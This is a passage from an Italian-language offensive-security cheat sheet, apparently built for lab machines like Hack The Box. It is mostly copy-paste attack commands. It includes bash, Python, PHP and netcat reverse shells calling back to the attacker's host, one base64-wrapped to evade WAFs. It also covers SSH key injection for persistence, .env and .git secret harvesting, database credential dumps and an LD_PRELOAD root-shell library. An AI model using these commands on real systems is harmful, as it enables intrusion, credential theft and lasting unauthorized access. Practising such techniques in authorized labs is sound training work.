#- -d 3 : profondità massima del crawl (3 livelli di link)
#- -o scans/katana_endpoints.txt : salva gli endpoint trovati su file
katana -u https://$DOMAIN -jc -d 3 -o scans/katana_endpoints.txt
```

### 3.5 Caccia alle Risorse Nascoste, File Sensibili & Asset (.git, .env, PCAP)
```bash
# 1. Controllo Immediato File Sensibili & Configurazioni
#> robots.txt spesso rivela percorsi che l'admin voleva nascondere; .env/.git espongono segreti e sorgenti
#- curl -s : modalità silenziosa
#- -k : ignora la verifica del certificato TLS
curl -sk https://$DOMAIN/robots.txt               # Percorsi esclusi dai crawler
curl -sk https://$DOMAIN/sitemap.xml              # Mappa del sito
curl -sk https://$DOMAIN/.env                     # Variabili d'ambiente / Segreti / API Keys
curl -sk https://$DOMAIN/.git/HEAD                # Test esposizione cartella repository Git
curl -sk https://$DOMAIN/config.php.bak           # Backup file di configurazione

# 2. Dump Repository .git Esposto (se .git/HEAD risponde 200)
#> Un .git esposto permette di ricostruire tutto il repository, incluse credenziali rimosse in commit passati
#- git-dumper <url/.git/> <dir> : scarica e ricostruisce il repository Git esposto nella cartella indicata
#- git log -p : mostra la cronologia completa dei commit con le differenze (patch) per cercare segreti rimossi
git-dumper https://$DOMAIN/.git/ files/git_dump/
cd files/git_dump && git log -p

# 3. Analisi di file PCAP scaricati (Ricerca credenziali in chiaro HTTP / FTP / Telnet)
#> Protocolli non cifrati trasmettono le credenziali in chiaro nel traffico: estraile direttamente dal pcap
#- tshark -r <file> : legge un file di cattura salvato (read) invece di catturare dal vivo
#- -Y "<filtro>" : filtro di visualizzazione (display filter) Wireshark sui comandi FTP USER/PASS
#- -T fields : stampa solo i campi selezionati invece del dettagliato
#- -e <campo> : campo da estrarre (qui comando e argomento FTP)
tshark -r files/capture.pcap -Y "ftp.request.command == USER || ftp.request.command == PASS" -T fields -e ftp.request.command -e ftp.request.arg
```

### 3.6 Ricerca & Esecuzione Exploit CVE Pubblici
```bash
# 1. Ricerca da riga di comando con searchsploit
#> Identificata versione esatta del software, cerca subito se esiste un exploit pubblico pronto
#- searchsploit "<termine>" : cerca nel database locale di Exploit-DB exploit corrispondenti
searchsploit "SoftwareName 1.2.3"
# Copia l'exploit nella cartella exploits/
#> Copia il PoC trovato nella tua cartella di lavoro invece di editarlo nel repository condiviso di searchsploit
#- -m <id|file> : copia (mirror) l'exploit indicato nella cartella corrente
searchsploit -m 12345.py exploits/

# 2. Setup ambiente virtuale Python isolato per PoC moderni
#> I PoC moderni richiedono dipendenze specifiche: isola in un venv per non rompere il tuo ambiente Python di sistema
#- python3 -m venv venv : crea un ambiente virtuale Python nella cartella venv
#- source venv/bin/activate : attiva l'ambiente (isola pip e i pacchetti)
#- pip install -r requirements.txt : installa le dipendenze del PoC (fallback su requests)
#- --target/--lhost/--lport : argomenti tipici del PoC (bersaglio, tuo IP e porta del listener)
cd exploits/
python3 -m venv venv && source venv/bin/activate
pip install -r requirements.txt 2>/dev/null || pip install requests
python3 exploit.py --target http://$DOMAIN --lhost $TUN0 --lport $LPORT
```

> [!faq] ❓ Troubleshooting Web — Cosa fare se sei bloccato
> 1. **Dà 403 Forbidden ovunque?** Controlla gli header `X-Forwarded-For: 127.0.0.1`, `X-Custom-IP-Authorization: 127.0.0.1` o proxy pass interni.
> 2. **Il fuzzing non trova nulla?** Cambia wordlist (passa da `raft` a `directory-list-2.3-medium.txt`) e testa estensioni non convenzionali (`.action`, `.do`, `.json`, `.api`).
> 3. **Hai trovato un vhost ma punta alla stessa pagina?** Cerca cartelle `/api/`, `/admin/`, `/v1/`, console Swagger o documentazione GraphQL (`/graphql`).
> 4. **Hai trovato credenziali ma nessun login web?** Prova le credenziali su SSH (porta 22), FTP (porta 21), SMB o database esposti.
> 5. **Approfondimenti su vettori complessi?** Consulta l'oracolo: **🌐 Web Exploiting Master Playbook (sezione 11)**.

---

## 4. Reverse Shells, Stabilizzazione PTY & Persistenza

Una volta individuato un punto di iniezione comandi o RCE, apri una shell interattiva stabile.

### 4.1 Setup Listener sulla tua Macchina
```bash
# Listener standard con supporto cronologia e frecce direzionali
#> rlwrap aggiunge cronologia comandi e frecce alla shell ricevuta: molto più comodo del semplice nc
#- rlwrap : avvolge nc aggiungendo readline (history e frecce)
#- nc -l : mette netcat in ascolto (listen)
#- -v : output verboso (mostra la connessione in entrata)
#- -n : niente risoluzione DNS (solo IP)
#- -p $LPORT : porta su cui ascoltare
rlwrap nc -lvnp $LPORT

# In alternativa, listener avanzato Penelope (auto-stabilizzante):
#> Penelope stabilizza automaticamente la shell (niente stty manuale): comodo quando vuoi risparmiare passaggi
#- penelope $LPORT : avvia il listener sulla porta indicata e stabilizza da solo la shell ricevuta
penelope $LPORT
```

### 4.2 Bulletproof Payloads Pronti all'Uso

> [!tip] ⭐ Payload Preferito Base64 Wrapped (Immune a caratteri speciali e WAF)
> ```bash
> # 1. Genera al volo il comando Base64 per la tua sessione:
> echo -n "bash -i >& /dev/tcp/$TUN0/$LPORT 0>&1" | base64 -w 0
> 
> # 2. Payload copia-incolla da eseguire sul target:
> printf <STRINGA_BASE64> | base64 -d | bash
> ```

```bash
# 1. Bash TCP Classico
#> Il payload più semplice: funziona ovunque ci sia bash, ma viene bloccato se il WAF filtra `/dev/tcp`
#- bash -c '<...>' : esegue la stringa come comando bash
#- bash -i : shell interattiva
#- >& /dev/tcp/IP/PORT : redirige stdout+stderr verso la connessione TCP (device virtuale di bash)
#- 0>&1 : collega anche stdin alla stessa connessione (shell bidirezionale)
bash -c 'bash -i >& /dev/tcp/'$TUN0'/'$LPORT' 0>&1'

# 2. Python3 Reverse Shell
#> Alternativa quando bash non è disponibile o è ristretto: quasi ogni sistema Linux ha Python3 installato
#- python3 -c '<...>' : esegue il codice Python passato come stringa
#- s.connect((IP,PORT)) : apre il socket verso il tuo listener
#- os.dup2(s.fileno(),0/1/2) : reindirizza stdin/stdout/stderr sul socket
#- pty.spawn("/bin/bash") : lancia bash dentro uno pseudo-terminale (shell più stabile)
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("'$TUN0'",'$LPORT'));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("/bin/bash")'

# 3. PHP Reverse Shell (One-Liner da webshell)
#> Da inserire in una webshell o in un parametro iniettabile di un'app PHP: niente file da caricare
#- php -r '<...>' : esegue il codice PHP passato come stringa
#- fsockopen(IP,PORT) : apre la connessione verso il listener
#- exec("/bin/sh -i <&3 >&3 2>&3") : lancia una shell con i descrittori agganciati al socket (fd 3)
php -r '$sock=fsockopen("'$TUN0'",'$LPORT');exec("/bin/sh -i <&3 >&3 2>&3");'

# 4. Mkfifo / Netcat senza flag -e
#> Se il tuo nc non supporta -e (versione "minimale" di default su molte distro), questo trucco con FIFO funziona comunque
#- mkfifo /tmp/f : crea una pipe con nome (named pipe) usata per il loop di I/O
#- cat /tmp/f | /bin/sh -i : invia alla shell ciò che arriva dalla pipe
#- | nc IP PORT >/tmp/f : l'output della shell va a nc e le risposte rientrano nella pipe (ciclo)
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc $TUN0 $LPORT >/tmp/f
```
> 🔗 Generatore universale di payload: [RevShells.com][(https://www.revshells.com/)

### 4.3 Full Interactive TTY Stabilization (Guida Step-by-Step)
Esegui esattamente questa sequenza per avere una shell completa con supporto `Ctrl+C`, `clear`, autocomplete Tab e corretta formattazione terminale:

```bash
# Step 1: Sul target, invoca uno pseudo-terminale Python
#> Trasforma la shell "dumb" ricevuta in uno pseudo-terminale reale: primo passo verso Ctrl+C e autocomplete funzionanti
#- python3 -c '<...>' : esegue il codice Python inline
#- pty.spawn("/bin/bash") : avvia bash dentro uno pseudo-terminale vero (non più una shell "dumb")
python3 -c 'import pty; pty.spawn("/bin/bash")'

# Step 2: Metti la shell in background
# Premi sulla tastiera: CTRL + Z

# Step 3: Sul tuo terminale locale Kali, disabilita l'echo dei caratteri e riporta la shell in foreground
#> Passa la gestione dei tasti speciali al terminale remoto invece che al tuo locale: così Ctrl+C non ti chiude la sessione
#- stty raw : disabilita l'elaborazione locale dei tasti (passa tutto grezzo alla shell remota)
#- -echo : non ristampa localmente i caratteri digitati
#- fg : riporta in primo piano la shell messa in background con Ctrl+Z
stty raw -echo; fg
# Premi INVIO due volte

# Step 4: Sul target, imposta le variabili di ambiente e le dimensioni corrette
#> Senza TERM impostato, clear/vim/less si comportano male o crashano nella shell remota
#- export TERM=xterm-256color : dichiara il tipo di terminale (abilita colori e controllo schermo)
export TERM=xterm-256color

# Adatta con i valori del tuo terminale (controlla con 'stty size' su Kali):
#> Allinea le dimensioni del terminale remoto al tuo: evita testo che va a capo nel punto sbagliato
#- stty rows 38 cols 160 : imposta righe e colonne della shell remota (usa i valori di 'stty size')
stty rows 38 cols 160
```

### 4.4 Upgrade Accesso SSH & Iniezione Chiave Pubblica (Authorized Keys)
Se l'utente ha una cartella home e la porta 22 è aperta, inietta la tua chiave pubblica per ottenere una sessione SSH stabile:

```bash
# Iniezione manuale chiave pubblica su Target (chiave ~/.ssh/htb.pub)
#> Una shell instabile diventa una sessione SSH solida e persistente: copia qui la tua chiave pubblica
#- mkdir -p ~/.ssh : crea la cartella .ssh se non esiste (-p non dà errore se già presente)
#- echo "<chiave>" >> authorized_keys : aggiunge la tua chiave pubblica agli accessi autorizzati
#- chmod 700 ~/.ssh / chmod 600 authorized_keys : permessi richiesti da sshd (altrimenti rifiuta la chiave)
mkdir -p ~/.ssh && echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA<LA_TUA_CHIAVE_PUBBLICA_QUI> kali@attacker" >> ~/.ssh/authorized_keys && chmod 700 ~/.ssh && chmod 600 ~/.ssh/authorized_keys

# Iniezione automatica chiave pubblica tramite server HTTP su Kali (curl su tun0)
#> Più veloce del copia-incolla manuale: il target scarica la tua chiave direttamente dal tuo server HTTP
#- curl -s http://$TUN0:8000/htb.pub : scarica in silenzio la tua chiave pubblica dal server HTTP su Kali
#- >> authorized_keys : la accoda al file degli accessi autorizzati
mkdir -p ~/.ssh && curl -s http://$TUN0:8000/htb.pub >> ~/.ssh/authorized_keys && chmod 700 ~/.ssh && chmod 600 ~/.ssh/authorized_keys

# Copia chiave SSH su target con ssh-copy-id (se conosci la password dell'utente)
#> Se hai già la password, ssh-copy-id automatizza l'iniezione della chiave senza editare file a mano
#- ssh-copy-id : installa la chiave pubblica nell'authorized_keys dell'utente remoto
#- -i ~/.ssh/htb.pub : chiave pubblica da installare
ssh-copy-id -i ~/.ssh/htb.pub $USER@$IP

# Connessione SSH con chiave privata dedicata
#> Da qui in poi accedi senza password: shell stabile, niente timeout né reverse shell da ricreare
#- ssh -i ~/.ssh/htb : usa questa chiave privata per autenticarsi (identity file)
ssh -i ~/.ssh/htb $USER@$IP
```

---

## 5. File Transfer (Attaccante ↔ Bersaglio)

Scegli il metodo di trasferimento in base agli strumenti disponibili sul sistema bersaglio.

### 5.1 Metodo HTTP Standard (Consigliato)
Lavora sempre in `/dev/shm` (filesystem in RAM, volatile e non scrive su disco):

```bash
# 1. Sulla tua macchina Kali (nella cartella files/):
#> Serve i tuoi tool via HTTP in un comando: il metodo più semplice e compatibile per trasferire file
#- python3 -m http.server 80 : avvia un server HTTP che serve la cartella corrente sulla porta 80
cd files/ && python3 -m http.server 80

# 2. Sul Target (scarica in /dev/shm con curl):
#> /dev/shm è scrivibile su quasi ogni sistema e non lascia tracce su disco (è RAM volatile)
#- curl -s : download silenzioso
#- -o linpeas.sh : salva la risposta con questo nome file
#- chmod +x : rende il file eseguibile
cd /dev/shm
curl -s http://$TUN0/linpeas.sh -o linpeas.sh && chmod +x linpeas.sh

# 3. Oppure con wget:
#> Alternativa a curl quando non è installato: wget è presente quasi ovunque
#- wget -O chisel : salva il file scaricato con questo nome (output document)
wget http://$TUN0/chisel -O chisel && chmod +x chisel
```

### 5.2 Metodo `/dev/tcp` Diretto (Senza curl, wget o netcat)
```bash
# 1. Sulla tua macchina Kali (invia il file su socket TCP):
#> Quando curl/wget/nc non sono disponibili sul target: nc in locale invia il file grezzo su un socket
#- nc -lvnp 9000 : netcat in ascolto (listen), verbose, no DNS, porta 9000
#- < files/chisel : invia il contenuto del file a chi si connette
nc -lvnp 9000 < files/chisel

# 2. Sul Target (legge direttamente dal socket del kernel):
#> /dev/tcp è una funzionalità del kernel bash, non un binario esterno: funziona anche su sistemi "spogli"
#- cat < /dev/tcp/IP/9000 : legge i byte dalla connessione TCP aperta da bash
#- > /dev/shm/chisel : salva il flusso ricevuto nel file
cat < /dev/tcp/$TUN0/9000 > /dev/shm/chisel
chmod +x /dev/shm/chisel
```

### 5.3 Metodo Base64 Copia-Incolla (Offline / Rete Ristretta)
```bash
# 1. Sulla tua macchina Kali (codifica il file in base64 su una sola riga):
#> Ultima spiaggia quando non c'è alcuna connettività diretta: trasforma il file in testo copia-incollabile
#- base64 -w 0 : codifica in base64 senza mandare a capo (una sola riga, più facile da copiare)
base64 -w 0 files/exploit > /tmp/exploit.b64 && cat /tmp/exploit.b64

# 2. Sul Target (incolla la stringa e decodifica):
#> Incolli la stringa nella shell remota e la decodifichi: funziona anche su reti isolate o filtrate
#- base64 -d : decodifica (decode) la stringa base64 tornando al file binario originale
echo "<STRINGA_BASE64>" | base64 -d > /dev/shm/exploit
chmod +x /dev/shm/exploit
```

---

## 6. Internal Reconnaissance & Movimento Laterale

Spesso il foothold iniziale ti assegna un utente di servizio (`www-data`, `asterisk`, `node`). Prima di puntare a `root`, devi spesso effettuare un movimento laterale verso un utente reale (`sedric`, `archivist`, `nathan`).

### 6.1 Orientarsi, Gruppi & File Accessibili dall'Utente Corrente
```bash
# 1. Identifica utente, UID, tutti i gruppi di appartenenza e login interattivi
#> Primo orientamento dopo il foothold: chi sei e quali utenti "reali" esistono da cui muoversi lateralmente
#- id : mostra UID, GID e tutti i gruppi dell'utente corrente
#- groups : elenca solo i nomi dei gruppi
#- grep -E -v 'nologin|false' : esclude (-v) gli account di servizio senza shell interattiva
whoami && id && groups
cat /etc/passwd | grep -E -v 'nologin|false'

# 2. File di proprietà dell'utente corrente (esclude /proc, /sys, /dev, venv, node_modules)
#> Vedi solo i file che ti appartengono davvero, filtrando il rumore di sistema e delle dipendenze
#- find / -user $(whoami) : cerca da / i file di cui sei proprietario
#- 2>/dev/null : scarta gli errori "Permission denied"
#- grep -v -E '<pattern>' : toglie dall'output il rumore di sistema e delle dipendenze
find / -user $(whoami) 2>/dev/null | grep -v -E '^/(proc|sys|dev)|venv|\.venv|site-packages|node_modules'

# 3. File appartenenti a uno specifico gruppo dell'utente
#> Un gruppo secondario spesso dà accesso a file che l'utente singolo non avrebbe (es. gruppo "adm" sui log)
#- find / -group <nome> : cerca i file appartenenti al gruppo indicato
find / -group <NOME_GRUPPO> 2>/dev/null | grep -v -E '^/(proc|sys|dev)|venv|\.venv|site-packages|node_modules'

# 4. Scanner automatico per tutti i gruppi secondari a cui appartiene l'utente corrente
#> Automatizza il controllo precedente su TUTTI i tuoi gruppi in un colpo solo
#- for g in $(id -Gn) : itera su tutti i nomi di gruppo dell'utente corrente
#- find / -group "$g" : per ciascun gruppo cerca i file appartenenti
for g in $(id -Gn); do echo -e "\n[+] File appartenenti al gruppo: $g"; find / -group "$g" 2>/dev/null | grep -v -E '^/(proc|sys|dev)|venv|\.venv|site-packages|node_modules'; done

# 5. File LEGGIBILI dall'utente corrente (-readable)
#> Mappa tutto ciò che puoi leggere: credenziali, chiavi e config altrui finiscono spesso qui per permessi lasciati larghi
#- -readable : trova solo i file leggibili dall'utente corrente
#- -type f : limita ai file regolari (no directory)
find / -readable -type f 2>/dev/null | grep -v -E '^/(proc|sys|dev|usr|lib)|venv|\.venv|site-packages|node_modules'
# Focus rapido sulle directory più sensibili:
#> Versione mirata della ricerca precedente: salta il rumore e guarda subito dove le credenziali si nascondono di solito
#- elenco percorsi : limita la ricerca alle cartelle dove più spesso finiscono credenziali
find /etc /home /opt /var/backups /var/www /srv /tmp -readable -type f 2>/dev/null

# 6. File e directory SCRIVIBILI dall'utente o dai suoi gruppi (-writable)
#> Un file scrivibile che gira come root o un'altra cartella scrivibile aprono privesc dirette (vedi sez. 13)
#- -writable : trova gli oggetti scrivibili dall'utente corrente
#- -type f / -type d : limita rispettivamente a file o directory
find / -writable -type f 2>/dev/null | grep -v -E '^/(proc|sys|dev)|venv|\.venv|site-packages|node_modules'
find / -writable -type d 2>/dev/null | grep -v -E '^/(proc|sys|dev)|venv|\.venv|site-packages|node_modules'

# 7. File ESEGUIBILI dall'utente corrente (-executable nei percorsi non standard)
#> Binari fuori dai path standard spesso sono script custom dell'amministratore: meritano un'occhiata
#- -executable : trova i file che puoi eseguire
#- percorsi non standard : limita a /opt /home /var ecc. dove stanno gli script custom
find /opt /home /var /tmp /dev/shm /srv -executable -type f 2>/dev/null | grep -v -E 'venv|\.venv|site-packages|node_modules'

# 8. File con ACL estese (Access Control Lists - contrassegnati da '+' in 'ls -l')
#> Le ACL concedono permessi invisibili al normale `ls -l`: un file "chiuso" potrebbe comunque essere tuo
# Le ACL possono concedere permessi r/w/x specifici al tuo utente o gruppo invisibili con il normale 'ls'
#- getfacl -s : salta (skip) i file con sole ACL di base (mostra solo quelli con ACL estese)
#- -R : ricorsivo nelle cartelle indicate
getfacl -s -R /etc /opt /home /var 2>/dev/null

# 9. Ispeziona la cronologia dei comandi passati
#> La history delle shell precedenti può contenere password, comandi sudo o percorsi utili lasciati da altri utenti
#- cat ~/.bash_history ~/.zsh_history ~/.python_history : legge le history delle shell (se leggibili)
cat ~/.bash_history ~/.zsh_history ~/.python_history 2>/dev/null
```

### 6.2 Processi di Sistema, Servizi & Timer in Esecuzione
```bash
# 1. Albero processi completo (esclude i kernel thread per una vista pulita)
#> Vedi la gerarchia reale dei processi: capisci quale servizio ha lanciato cosa e con quali argomenti
#- ps -ef : elenca tutti i processi in formato completo (utente, PID, PPID, comando)
#- --forest : mostra la gerarchia padre-figlio ad albero
#- grep -v "\[.*\]" : esclude i kernel thread (quelli tra parentesi quadre)
ps -ef --forest | grep -v "\[.*\]"

# 2. Processi eseguiti da root con argomenti e comandi completi
#> Gli argomenti dei processi root a volte contengono password o path interessanti passati in chiaro sulla riga di comando
#- ps auxww : tutti i processi con riga di comando completa (ww = niente troncamento)
#- grep '^root' : tiene solo i processi di root
ps auxww | grep '^root' | grep -v "\[.*\]"

# 3. Servizi Systemd attualmente attivi
#> I servizi in esecuzione indicano quali demoni girano (spesso come root) e potenziali vettori di abuso
#- list-units --type=service : elenca le unità di tipo servizio
#- --state=running : solo quelle in esecuzione (--all = anche le inattive)
systemctl list-units --type=service --state=running 2>/dev/null
systemctl list-units --type=service --all

# 4. Timer pianificati di Systemd (il sostituto moderno dei cron job)
#> I timer systemd sono il cron moderno: un timer root che esegue uno script scrivibile è privesc immediata
#- list-timers --all : elenca tutti i timer (anche quelli non ancora scattati)
systemctl list-timers --all 2>/dev/null
```

### 6.2.1 Pacchetti installati, aggiornamenti di sicurezza & CVE locali

Non controllare manualmente ogni pacchetto alla cieca: parti dai servizi attivi o attivabili, identifica il pacchetto Debian/Ubuntu che li fornisce, recupera la versione esatta e confrontala con gli avvisi di sicurezza della distribuzione. Gli scanner automatici possono non conoscere CVE molto recenti.

```bash
# Pacchetti aggiornabili e relative versioni installata/candidata
#> Un pacchetto non aggiornato alla patch di sicurezza è spesso la privesc più rapida su macchine datate
#- apt list --upgradable : elenca i pacchetti con una versione più recente disponibile
apt list --upgradable 2>/dev/null

# Versione esatta di un pacchetto specifico
#> Conferma la versione esatta del pacchetto sospetto da confrontare con gli avvisi CVE della distro
#- dpkg-query -W -f='...' : mostra nome e versione dei pacchetti nel formato indicato
#- apt-cache policy <pkg> : mostra versione installata e candidata di un pacchetto
dpkg-query -W -f='${Package} ${Version}\n' packagekit packagekit-tools 2>/dev/null
apt-cache policy packagekit packagekit-tools 2>/dev/null

# Individua servizi PackageKit/Polkit e stato D-Bus
#> PackageKit/Polkit girano spesso con privilegi elevati via D-Bus: verifica se sono attivi prima di cercarne CVE
#- systemctl list-units --all : elenca tutte le unità; il grep filtra PackageKit/Polkit
#- busctl list : elenca i servizi registrati sul bus D-Bus di sistema
systemctl list-units --all 2>/dev/null | grep -iE 'packagekit|polkit'
ps auxww | grep -iE 'packagekit|polkit' | grep -v grep
busctl list 2>/dev/null | grep -iE 'packagekit|policykit'

# Audit CVE dei pacchetti Ubuntu/Debian (se installato)
#> Se disponibile, questi tool incrociano automaticamente i pacchetti installati con il database CVE della distro
#- debsecan --suite "$(lsb_release -cs)" : controlla i CVE noti per la release in uso
#- --format summary : output riassuntivo invece del dettaglio per pacchetto
debsecan --suite "$(lsb_release -cs)" --format summary 2>/dev/null
ubuntu-security-status 2>/dev/null
pro security-status 2>/dev/null
```

Esempio di triage: se `apt list --upgradable` mostra `packagekit` con una versione installata più vecchia della candidata, verifica la versione corretta nell’Ubuntu Security Notice/CVE database. Per Ubuntu 24.04, `packagekit` precedente a `1.2.8-2ubuntu1.5` è associato a CVE-2026-41651; la sola presenza del servizio D-Bus `(activatable)` non dimostra però che il percorso sia sfruttabile.

### 6.3 Configurazioni Nginx, Reverse Proxy & Virtual Hosts
```bash
# 1. Legge tutte le configurazioni Nginx abilitate e vhost
#> Le config nginx rivelano altri vhost, servizi interni proxati e percorsi non trovati dal fuzzing esterno
#- cat <file...> : concatena e stampa i file di config principali e i vhost abilitati
cat /etc/nginx/nginx.conf /etc/nginx/sites-enabled/* /etc/nginx/conf.d/* 2>/dev/null

# 2. Cerca regole di proxy_pass, percorsi root e restrizioni allow/deny
#> Un proxy_pass verso localhost:PORTA indica un servizio interno raggiungibile solo passando da qui
#- grep -r : ricerca ricorsiva nella cartella di config
#- -n : mostra il numero di riga di ogni match
#- -E '<pattern>' : regex estesa che cerca direttive chiave (proxy_pass, root, allow/deny...)
grep -rn -E 'proxy_pass|root|fastcgi_pass|allow|deny|auth_basic' /etc/nginx/ 2>/dev/null
```

### 6.4 Configurazioni, Sorgenti & Credenziali dell'Applicazione (es. Marimo, Flask, Node)
```bash
# 1. Esplora directory applicative tipiche
#> Le applicazioni locali (web, backend) nascondono quasi sempre credenziali riusabili: parti da qui
#- ls -l : elenco dettagliato (permessi, proprietario, dimensione)
#- -a : mostra anche i file nascosti (dotfile come .env)
ls -la /var/www /opt /app /srv ~/ 2>/dev/null

# 2. Cerca file di configurazione (.env, yaml, toml, json, ini, conf)
#> I file di config sono il posto più probabile dove trovare credenziali di database o API in chiaro
#- -maxdepth 4 : limita la ricerca a 4 livelli di profondità (più veloce)
#- -type f : solo file regolari
#- \( -name "*.env" -o ... \) : insieme di estensioni di config da cercare (OR logico)
find /var/www /opt /app ~/ /etc -maxdepth 4 -type f \( -name "*.env" -o -name "*.json" -o -name "*.yaml" -o -name "*.toml" -o -name "*.conf" -o -name "*.ini" \) 2>/dev/null | grep -v -E 'node_modules|\.git|vendor|cache|venv|\.venv|site-packages'

# 3. Ricerca chiavi API, password e segreti nei sorgenti applicativi
#> Grep ad ampio spettro nei sorgenti: spesso le credenziali sono hardcoded invece che in un file di config
#- grep -r : ricerca ricorsiva nei sorgenti
#- -n : numero di riga
#- -i : case-insensitive
#- -E '<pattern>' : regex con le parole chiave tipiche dei segreti
grep -rn -i -E 'password|secret|token|api_key|jwt|auth|credential' /var/www /opt /app ~/ 2>/dev/null | grep -v -E 'node_modules|\.git|vendor|cache|venv|\.venv|site-packages|test'

# 4. Cerca chiavi SSH private esposte
#> Una chiave privata trovata ti fa entrare come un altro utente via SSH senza bisogno di password
#- find / -name "id_rsa" -o -name ... : cerca i tipici nomi di file di chiavi private (-o = OR)
find / -name "id_rsa" -o -name "id_ecdsa" -o -name "*.pem" 2>/dev/null
```

### 6.5 Endpoint API Interni, Rotte & Socket Locali
```bash
# 1. Cerca rotte API e percorsi nei sorgenti del backend
#> Leggendo il codice sorgente scopri endpoint interni non documentati e non trovabili dal fuzzing web esterno
#- grep -r -n : ricerca ricorsiva con numero di riga
#- -E '<pattern>' : regex che cerca definizioni di rotte (Flask @app.route, Express app.get, ecc.)
grep -rn -E '(@app\.route|app\.(get|post|put|delete)|/api/|route\()' /var/www /opt /app ~/ 2>/dev/null

# 2. Mostra porte TCP/UDP in ascolto con mapping pulito Protocollo, Indirizzo e Servizio Systemd (anche da utente non-root)
#> Le porte in ascolto solo su localhost sono servizi interni non esposti: spesso raggiungibili solo da qui, con un vantaggio enorme
#- ss -t -u : mostra socket TCP e UDP
#- -l : solo quelli in ascolto (listening)
#- -p : mostra il processo proprietario; -n numerico; -e info estese
#- awk / column -t : riformatta l'output in colonne allineate
ss -tulpne | awk 'NR>1 {print $1, $5, $(NF-1)}' | column -t

# 3. Fallback standard porte aperte su localhost
#> Alternativa quando ss non è disponibile o i permessi limitano l'output del comando precedente
#- ss -tulpn : stessa vista senza riformattazione; netstat -tulpn come fallback se ss manca
ss -tulpn || netstat -tulpn

# 4. Socket UNIX locali e canali IPC attivi
#> I socket UNIX (es. Docker, DB) a volte non richiedono autenticazione se già raggiungibili localmente
#- ss -x : mostra i socket UNIX
#- -a : tutti (anche non in ascolto); -p processo proprietario
ss -x -a -p 2>/dev/null || netstat -x -p 2>/dev/null
```

### 6.6 Dump di Database Locali (MySQL, Postgres, SQLite)
```bash
# MySQL Locale (usando credenziali scoperte nei file di config):
#> Con le credenziali trovate nei file di config dell'app, accedi direttamente al database locale e dumpa gli utenti
#- -u $USER : utente del database
#- -p$PASS : password attaccata al flag senza spazio (obbligatorio per -p)
#- -D <DB> : seleziona il database da usare
#- -e "<query>" : esegue la query ed esce (modalità non interattiva)
mysql -u $USER -p$PASS -e "SHOW DATABASES;"
mysql -u $USER -p$PASS -D <DB> -e "SELECT username, password FROM users;"

# SQLite Locale:
#> SQLite non richiede credenziali: basta trovare il file .db e lo apri direttamente
#- find / -name "*.db" -o ... : cerca i tipici file di database SQLite (-o = OR)
#- sqlite3 <file> ".tables" : elenca le tabelle del database
#- sqlite3 <file> "<query>" : esegue una query SQL sul file
find / -name "*.db" -o -name "*.sqlite" -o -name "*.sqlite3" 2>/dev/null
sqlite3 database.db ".tables"
sqlite3 database.db "SELECT * FROM users;"
```

### 6.7 Switch Utente
Non appena trovi o cracchi una password:
```bash
# Passa all'utente individuato inserendo la password trovata
#> Il movimento laterale: da utente di servizio (www-data) a utente reale, spesso un passo necessario prima di root
#- su - <utente> : diventa l'utente indicato; il trattino carica il suo ambiente/login completo (HOME, PATH, profilo)
su - <nome_utente>
```

> [!warning] ⚠️ Rabbit Hole Check — Come non perdere tempo
> - **Hash non craccabili**: Se trovi hash lunghi/casuali nei DB e dopo 2 minuti con `rockyou.txt` + `best66.rule` Hashcat dà `Exhausted`, fermati: probabilmente non è la strada per la PrivEsc *(es. hash SHA1 in Connected)*.
> - **Servizi locali complessi**: Prima di scrivere exploit per demoni interni, verifica sempre se esistono binari SUID, permessi `sudo -l` o task pianificati (`incron`/`cron`).

---

## 7. Privilege Escalation Sistematica a Livelli

Segui questa checklist rigorosamente ordinata dal controllo più rapido (0-2 minuti) alle tecniche avanzate.

```
[LIV 1: Quick Wins (sudo -l, Capabilities, SUID + GTFOBins)]
  ↓
[LIV 2: Gruppi Speciali (docker, lxd, disk, adm, shadow)]
  ↓
[LIV 3: Sudo Avanzato & Python Injection (.pth)]
  ↓
[LIV 4: Automazione, Cron & Incron (/etc/incron.d/, pspy64, script source)]
  ↓
[LIV 5: Servizi Locali, Debuggers & Sockets (Node Inspector 9229, SCM_RIGHTS)]
  ↓
[LIV 6: Automated Enumeration (LinPEAS Red/Yellow Triage)]
  ↓
[LIV 7: Kernel & FUSE Exploits (OverlayFS, PwnKit, Dirty Pipe)]
```

---

### Livello 1: Quick Wins Manuali (0-2 Minuti)

#### 1. Sudo Privileges (`sudo -l`)
```bash
# Controlla comandi eseguibili come root
#> SEMPRE il primo comando di privesc: in 10 secondi mostra se hai già una via diretta a root
#- sudo -l : elenca i comandi che puoi eseguire via sudo (e se richiedono password)
sudo -l

# Se vedi NOPASSWD su un binario, cerca immediatamente su GTFOBins (https://gtfobins.github.io/)
# Se vedi env_keep+=LD_PRELOAD -> compila ed esegui la libreria condivisa:
#> Se sudo preserva LD_PRELOAD, questa libreria si carica PRIMA del binario consentito ed esegue codice tuo come root
#- gcc -fPIC : genera codice indipendente dalla posizione (richiesto per le librerie condivise)
#- -shared : produce una libreria condivisa (.so) invece di un eseguibile
#- -nostartfiles : non collega i file di startup (permette di usare _init come entry point)
#- sudo LD_PRELOAD=/tmp/pe.so <cmd> : forza il preload della tua libreria prima del comando consentito
printf '%s\n' \
  '#define _GNU_SOURCE' \
  '#include <stdio.h>' \
  '#include <stdlib.h>' \
  '#include <unistd.h>' \
  'void _init() {' \
  '    unsetenv("LD_PRELOAD");' \
  '    setgid(0); setuid(0);' \
  '    system("/bin/bash");' \
  '}' > /tmp/pe.c
gcc -fPIC -shared -nostartfiles -o /tmp/pe.so /tmp/pe.c
sudo LD_PRELOAD=/tmp/pe.so <COMANDO_CONSENTITO>
```

#### 2. Linux Capabilities (`getcap`)
Le capabilities assegnano privilegi di root a singoli binari senza bit SUID:
```bash
# Cerca tutte le capabilities abilitate sul filesystem
#> Le capabilities sono un SUID "moderno" spesso dimenticato dagli scanner: controllale sempre a parte
#- getcap -r / : cerca ricorsivamente da / i file con capabilities impostate
getcap -r / 2>/dev/null

# Se trovi cap_setuid su python:
#> Con cap_setuid il binario può diventare root da solo: imposti UID 0 e apri una shell root
#- os.setuid(0) : imposta l'UID effettivo a 0 (root), possibile grazie alla capability cap_setuid
